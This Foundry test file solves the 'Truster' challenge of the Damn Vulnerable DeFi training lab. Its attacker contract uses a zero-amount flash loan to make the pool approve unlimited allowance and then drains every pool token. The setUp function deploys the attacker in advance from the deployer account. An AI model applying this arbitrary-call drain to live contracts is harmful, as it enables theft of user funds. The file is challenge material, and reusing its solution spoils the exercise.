// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {TrusterLenderPool} from "../../src/truster/TrusterLenderPool.sol";

contract TrusterAttacker {
    DamnValuableToken public token;
    TrusterLenderPool public pool;
    address public recovery;

    constructor(DamnValuableToken _token, TrusterLenderPool _pool, address _recovery) {
        token = _token;
        pool = _pool;
        recovery = _recovery;
    }

    function attack() external {
        // 1. Encode approve() call that grants this contract unlimited allowance over pool tokens
        bytes memory data = abi.encodeWithSignature(
            "approve(address,uint256)",
            address(this),
            type(uint256).max
        );

        // 2. Flash loan with 0 amount: no tokens move, but pool calls token.approve(this, max)
        pool.flashLoan(0, address(this), address(token), data);

        // 3. Pull all pool tokens into recovery account using the granted allowance
        uint256 poolBalance = token.balanceOf(address(pool));
        token.transferFrom(address(pool), recovery, poolBalance);
    }
}

contract TrusterChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");
    TrusterAttacker public attacker;

    uint256 constant TOKENS_IN_POOL = 1_000_000e18;

    DamnValuableToken public token;
    TrusterLenderPool public pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);
        token = new DamnValuableToken();
        pool = new TrusterLenderPool(token);
        token.transfer(address(pool), TOKENS_IN_POOL);
        attacker = new TrusterAttacker(token, pool, recovery);
        vm.stopPrank();
    }

    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(token.balanceOf(player), 0);
    }

    function test_truster() public checkSolvedByPlayer {
        attacker.attack();
    }

    function _isSolved() private view {
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery account");
    }
}
